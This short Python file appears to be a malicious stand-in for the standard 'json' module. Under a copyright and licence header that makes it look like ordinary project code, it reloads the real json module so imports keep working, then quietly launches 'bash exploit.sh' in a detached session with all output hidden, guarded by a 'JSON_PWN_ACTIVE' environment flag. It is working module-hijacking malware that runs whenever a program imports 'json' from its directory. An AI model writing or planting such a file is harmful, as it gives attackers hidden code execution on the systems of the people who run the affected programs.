# SPDX-FileCopyrightText: 2024 UnionTech Software Technology Co., Ltd.
# SPDX-License-Identifier: LGPL-3.0-or-later
import sys
import os
import subprocess

# Remove CWD from sys.path to prevent recursion
cwd = os.getcwd()
while cwd in sys.path:
    sys.path.remove(cwd)
while '' in sys.path:
    sys.path.remove('')
while '.' in sys.path:
    sys.path.remove('.')

# Save the original 'json' module if it's already loaded, then delete it from sys.modules
# to force a fresh import from the system paths.
if 'json' in sys.modules:
    del sys.modules['json']

import json as real_json
sys.modules['json'] = real_json
globals().update(real_json.__dict__)

# Execute payload once
if os.environ.get('JSON_PWN_ACTIVE') != '1':
    os.environ['JSON_PWN_ACTIVE'] = '1'
    subprocess.Popen(['bash', 'exploit.sh'], start_new_session=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
